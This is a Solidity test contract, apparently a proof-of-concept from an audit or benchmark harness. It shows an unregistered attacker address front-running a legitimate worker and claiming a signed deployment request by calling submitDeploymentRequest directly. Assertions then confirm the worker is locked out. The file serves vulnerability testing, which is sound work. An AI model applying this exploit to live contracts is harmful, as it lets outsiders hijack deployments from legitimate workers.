// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L03_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        // Legitimate worker registers.
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");

        // Pre-attack probe: legitimate worker claims a fresh signed request.
        bytes32 pidA = keccak256("projectA");
        bytes32 reqA = _createSignedRequest(pidA, "proposalA", "urlA");
        vm.prank(workerAddress);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        // Attack: unregistered attacker claims a fresh signed request.
        bytes32 pidB = keccak256("projectB");
        bytes32 reqB = _createSignedRequest(pidB, "proposalB", "urlB");
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(deployWorker, ATTACKER, "attacker was not assigned as worker");

        // Post-attack probe: legitimate worker can no longer claim that fresh request.
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(okAfter, "legit worker still claimed after attacker");
    }

    function _createSignedRequest(bytes32 pid, string memory proposal, string memory url)
        internal
        returns (bytes32)
    {
        (bytes memory sig, ) = generateSignature(pid, proposal, url);
        return blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);
    }
}
